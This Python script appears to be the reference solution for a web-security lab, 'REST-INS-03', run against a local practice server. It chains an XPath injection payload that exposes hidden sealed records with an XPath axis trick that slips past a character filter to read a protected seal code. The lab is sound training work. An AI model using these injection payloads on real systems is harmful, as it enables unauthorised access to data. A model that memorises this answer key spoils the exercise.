#!/usr/bin/env python3
"""REST-INS-03 reference solution: Records Centre archive, from a hypermedia link to a sealed box.

1. REST: GET /api/v2/archives (the documented entry). Its _links.index leads to /api/v2/archives/index{?series}.
2. REST, basic injection: series=' or @status='sealed lists the sealed boxes the index hides, with their custodian.
   The Orion Freight box is BOX-7731; its desk is withheld and its label link needs ?desk=.
3. Page: /employees/<custodian> gives the custodian's office and department. Desk codes are <site>-<department>
   (as in the open boxes' links); /api/v2/sites and /api/v2/departments give the codes.
4. REST, XPath 1.0 techniques: the box's section is the last step of the query, and only / \\ .. and quotes are
   refused, so the section following-sibling::seal-register returns the desk's seal register: the seal code.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-03"
USERNAME = "jordan.reyes"
BOX_LABEL = "Orion Freight"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """Bearer token for the API, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()

    def call(self, method, path, body=None, content_type=None, page=False):
        headers = {"Accept": "text/html" if page else "application/json"}
        if self.token and not page:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def json(self, path):
        status, text = self.call("GET", path)
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}


def error_code(payload):
    return (payload.get("error") or {}).get("code") if isinstance(payload, dict) else None


def expand(template, **values):
    """RFC 6570 for the two forms the API uses: {?name} (query) and a plain {name}."""
    def query(match):
        names = [n for n in match.group(1).split(",") if n in values]
        return ("?" + urllib.parse.urlencode({n: values[n] for n in names})) if names else ""
    path = re.sub(r"\{\?([^}]+)\}", query, template)
    return re.sub(r"\{([^}]+)\}", lambda m: urllib.parse.quote(str(values.get(m.group(1), "")), safe=""), path)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.call("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                          "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1 (REST): the documented entry, and the link it gives.
    status, series = c.json("/api/v2/archives")
    index = ((series.get("_links") or {}).get("index") or {}).get("href")
    if status != 200 or not index:
        finish(False, reason=f"GET /api/v2/archives gave no index link (HTTP {status})")
    codes = [s.get("code") for s in series.get("series") or []]
    log(f"series {codes}; index link {index}")
    status, listing = c.json(expand(index, series=codes[0]))
    sample = next((b["_links"]["label"]["href"] for b in listing.get("boxes") or [] if b.get("desk")), "")
    log(f"open box link: {sample}")

    # Step 2 (REST, basic injection): the series is quoted in the index query; make the predicate hold for
    # sealed boxes.
    payload = "' or @status='sealed"
    status, listing = c.json(expand(index, series=payload))
    boxes = listing.get("boxes") or []
    log(f"series={payload!r}: HTTP {status} {error_code(listing) or ''} {[b.get('id') for b in boxes]}")
    sealed = [b for b in boxes if b.get("status") == "sealed"]
    if status != 200 or not sealed:
        finish(False, reason=f"the index does not list sealed boxes (HTTP {status} {error_code(listing)})")
    box = next((b for b in sealed if BOX_LABEL.lower() in (b.get("label") or "").lower()), sealed[-1])
    label_link = box["_links"]["label"]["href"]
    log(f"target {box['id']} '{box.get('label')}', custodian {box.get('custodian')}, link {label_link}")

    # Step 3 (page): the custodian's profile gives the office and the department.
    status, text = c.call("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.call("POST", "/login", form, "application/x-www-form-urlencoded", page=True)
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, profile = c.call("GET", f"/employees/{urllib.parse.quote(box['custodian'], safe='')}", page=True)
    if status != 200:
        finish(False, reason=f"the custodian's profile page is not available (HTTP {status})")
    page_text = html.unescape(profile)
    status, sites = c.json("/api/v2/sites")
    site = next((s["code"] for s in sites.get("sites") or [] if s.get("name") and s["name"] in page_text), None)
    department = re.search(r'href="/departments\?code=([A-Za-z0-9-]+)"', profile)
    department = department.group(1) if department else None
    if department is None:
        status, departments = c.json("/api/v2/departments")
        department = next((d["code"] for d in departments.get("departments") or []
                           if d.get("name") and d["name"] in page_text), None)
    if not site or not department:
        finish(False, reason=f"could not read the custodian's site and department (site={site}, department={department})")
    desk = f"{site}-{department}"
    log(f"custodian {box['custodian']}: site {site}, department {department} -> desk {desk}")

    status, label = c.json(expand(label_link, desk=desk))
    log(f"label at {desk}: HTTP {status} {[e.get('text') for e in label.get('entries') or []]}")
    if status != 200:
        finish(False, reason=f"the box is not held at desk {desk} (HTTP {status} {error_code(label)})")
    contents_path = f"/api/v2/archives/boxes/{urllib.parse.quote(box['id'], safe='')}/contents?desk={desk}"
    status, contents = c.json(contents_path)
    log(f"contents: HTTP {status} {error_code(contents)}")

    # Step 4 (REST, XPath 1.0 techniques): the section is the last location step. Without / or .., an axis
    # still reaches the desk's seal register next to the box.
    section = "following-sibling::seal-register"
    path = (f"/api/v2/archives/boxes/{urllib.parse.quote(box['id'], safe='')}/"
            f"{urllib.parse.quote(section, safe='')}?desk={urllib.parse.quote(desk, safe='')}")
    status, register = c.json(path)
    entries = register.get("entries") or []
    log(f"section {section}: HTTP {status} {error_code(register) or ''} {entries}")
    seal = next((e.get("text") for e in entries if e.get("box") == box["id"] and e.get("text")), None)
    if status != 200 or not seal:
        finish(False, reason=f"the seal register is not readable (HTTP {status} {error_code(register)})")
    finish(True, box=box["id"], desk=desk, seal_code=seal)


if __name__ == "__main__":
    main()
